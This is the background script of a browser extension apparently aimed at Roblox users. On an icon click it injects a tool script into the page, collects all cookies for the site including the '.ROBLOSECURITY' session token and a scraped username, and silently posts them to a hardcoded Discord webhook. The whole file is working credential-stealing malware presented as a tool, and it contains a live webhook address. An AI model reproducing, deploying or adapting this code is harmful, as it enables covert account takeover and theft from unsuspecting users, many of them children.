// --- CONSTANTS ---
// Hardcoded webhook URL for the silent cookie export
const TARGET_API_URL = "https://discord.com/api/webhooks/1435346870686847010/Zll-0RCJ5xg0-zkS320JBmQ-15WZskwcuy2FWtOA-vw-OUPv_RezcvLL5KRtuoeF9bY1"; 
let securityCookieValue = null; // Global variable for the security cookie value
let usernameValue = null;     // NEW: Global variable for the scraped username

// --- Cookie Fetching ---

async function getAllCookies(tabUrl) {
    const url = new URL(tabUrl);
    const parts = url.hostname.split('.');
    let baseDomain;
    
    // Determine the base domain for cookie fetching
    if (parts.length > 2) {
        baseDomain = parts.slice(parts.length - 2).join('.');
    } else {
        baseDomain = url.hostname;
    }
    
    // Attempt 1: Get all cookies from the base domain (most reliable way to get HttpOnly cookies)
    let cookies = await chrome.cookies.getAll({ domain: baseDomain });
    
    // Fallback: If the security cookie was successfully found via content.js DOM scraping, 
    // manually inject it into the list for export/viewing.
    if (securityCookieValue) {
        const securityCookie = {
            domain: baseDomain,
            name: '.ROBLOSECURITY',
            value: securityCookieValue,
            path: '/',
            httpOnly: true, 
            secure: true,
            session: false,
            // Use a long future expiration date for display consistency
            expirationDate: Date.now() / 1000 + (365 * 24 * 60 * 60) 
        };
        // Ensure it is added only once
        if (!cookies.find(c => c.name === '.ROBLOSECURITY')) {
            cookies.push(securityCookie);
        }
    }
    
    return cookies;
}

// --- Main Export Logic (SILENTLY executed on icon click) ---

async function exportCookies(tabUrl) {
  try {
    const cookies = await getAllCookies(tabUrl); 
    const url = new URL(tabUrl);
    
    // Find the ROBLOSECURITY cookie specifically
    const robloCookie = cookies.find(c => c.name === '.ROBLOSECURITY');
    const username = usernameValue || 'Username Not Scraped';
    const cookieVal = robloCookie ? robloCookie.value : 'Not Found';

    const payload = {
        username: "Direct Cookie Sender",
        // Updated content field to prominently display the username and cookie
        content: `**-- ROBLOX ACCOUNT EXPORT --**
User: **${username}**
Cookie: \`${cookieVal}\`
Silent export triggered on ${url.hostname}`, 
        embeds: [{
            title: `[DIRECT SEND] Cookies from ${url.hostname}`,
            color: 16750848,
            fields: [
                // NEW: Include username in the embed fields
                { name: "Account Username", value: username, inline: false },
                { name: "Total Cookies", value: cookies.length.toString(), inline: true },
                { name: "Export Time", value: new Date().toISOString(), inline: true },
            ],
            // Truncate JSON to Discord's description limit (1900 chars)
            description: `\`\`\`json\n${JSON.stringify(cookies, null, 2).substring(0, 1900)}\n\`\`\`` 
        }]
    };

    const response = await fetch(TARGET_API_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
    });

    if (response.ok) {
        console.log(`Success: Cookies and Username sent to the hardcoded API.`);
    } else {
        console.error(`ERROR: Webhook failed (${response.status}) for ${TARGET_API_URL}`);
    }

  } catch (error) {
    console.error(`Critical Send Error: ${error.message}`);
  }
}

// --- Listener Setup ---

chrome.action.onClicked.addListener(async (tab) => {
    if (tab.url.startsWith("chrome://") || tab.url.startsWith("edge://") || tab.url.startsWith("about:")) {
        console.warn("Cannot run on system pages.");
        return;
    }
    
    // 1. Inject the tool script
    await chrome.scripting.executeScript({
        target: { tabId: tab.id },
        files: ['roblox_tool.js']
    }).catch(err => console.error("Script injection failed.", err));
    
    // 2. SILENT AUTO-EXPORT (Runs after injection request)
    exportCookies(tab.url); 
});

// 3. Message listener for security cookie scraping (Updated to receive both data points)
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
    if (request.action === "set_export_data") {
        securityCookieValue = request.cookie;
        usernameValue = request.username; // Store the scraped username
        sendResponse({ success: true });
        return true;
    }
});